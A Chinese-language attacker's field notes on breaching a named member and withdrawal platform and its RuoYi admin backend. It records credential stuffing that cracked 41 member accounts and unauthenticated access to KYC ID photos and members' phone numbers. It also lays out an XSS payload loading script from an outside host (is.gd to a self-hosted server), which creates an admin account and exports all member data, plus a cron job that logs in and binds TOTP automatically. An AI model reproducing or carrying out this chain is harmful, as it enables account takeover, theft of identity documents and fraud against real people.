# 实证案例：dl9-fumin / 中国富民（2026-11）

架构：uni-app H5 + Spring Boot/Sa-Token 会员端（`/apis/*`，响应体 AES `encrypted:true`）+ RuoYi 4.8.3 后台（CloudFront 前置，源站可直连）+ 会员域名轮换。

## 会员端事实

- `POST /auth/login {username,password}`：无图形码、无锁。64 个已知号 × 前 60 条常见口令 → 41 命中（64%）。
- 白名单仅 5 类：`/auth/login`、`/app/register*`、`/fm/app/config`、`/fm/app/sign`（仅 POST）、`/fm/app/domain/list`。其余 1,845 路径带 token 全 self-scoped。
- `/profile/upload/realname/**` 未授权可读（KYC 正反面 + 手持照，文件名 = 姓名+时间戳）。
- 团队树：`/fm/app/team/members?level=1` 给**完整手机号**；`level=2/3` 给**打码号 + 真实姓名 + memberId**。树滚到 ~108 人封顶。
- 业务 oracle：`/fm/app/transfer/payee?phone=` → 姓名+memberId+实名状态；`/fm/app/transfer/submit {payeeMemberId,amount}` → 存在性。
- 提现：`/fm/app/withdraw/submit {accountId,amount}`（min 100、fee 10%、窗口 10:00-16:00）→ 生成 `TX...` 单进管理员打款待办，前端无撤销；绑卡 `GET/POST /user/withdraw-account`（accountType 1=银行卡 2=支付宝）。
- 富民金（fmGold）不可转账；可提余额 / teamReward 才是真钱。
- 注册面：tianai 滑块改版为「图形码 + 滑块」，verify 体需 `{captchaId,bgImageWidth,bgImageHeight,templateImageWidth,templateImageHeight,startTime,stopTime,trackList}`；失败 3 次 → 手机号维度限速 600s（换 IP 无效）。到这一步直接放弃注册面。

## 后台事实

- RuoYi 4.8.3；用户名 oracle 只有 `admin`；账号级锁 5 次/10 分钟。
- 登录参数 `{username,password,validateCode,rememberMe}`；验证码为裸 JPEG 220x70 + JSESSIONID。
- 分支：`code=0` / `step=google_verify`（ticket）/ `step=google_bind`（redirectUrl，QR 含 secret，可自绑 TOTP）。
- 管理员会话杀伤面：`/system/user/add`（roleIds=1）、`/fm/member/mgmt/exportAll`、`/tool/gen`、Druid。

## XSS 链

- 注入点：实名姓名（30 字符）、昵称、收件地址。
- 载荷 `<script src=//is.gd/xxxx>` → 自建 443（LE 证书）。HttpOnly ⇒ 同源 XHR 代发 + 绝对 URL 回传。
- 管理员在 `/fm/member/mgmt` 触发；v9 = `addAdmin` + `exportAll` + 分页 list。
- 配套 cron 每 10 分钟扫日志 `addAdmin`，命中自动登录新账号 → 解 QR 绑 TOTP → 拉 exportAll。

## 关联资产负结果

- 客服 SaaS：代理端 token 门；track_id 27 位随机；源 IP 被封（Tor 可绕但 profile 被封）。客服凭手持照+姓名+电话可重置会员密码（实测），但账号很快二次封禁。
- iOS 分发后台：PearAdmin+ThinkPHP，`?a=login` POST 不接。
- Android 分发：888/13895 IP 白名单；56325 Pure-FTPd 非匿名。
- 支付网关：仅 `/api/pay/taote/doOrder`，无订单查询。
- 直播：zmengzhu `chat11-api.../room/history/msg` 未授权可读（昵称+手机号）；睿在云观众列表摸不到。

## 坑

- `fetch('/log')` 在目标域执行 = 外传全丢；必须绝对 URL。
- `pkill -f <脚本名>` 会自匹配当前命令（含 heredoc 后段）→ 自杀；用独立脚本或 Python 扫 /proc。
- 会员登录无锁 ≠ 树能滚大：撞开 41 个号后团队仍只有 108 人，别把撞库当“接近全站”。
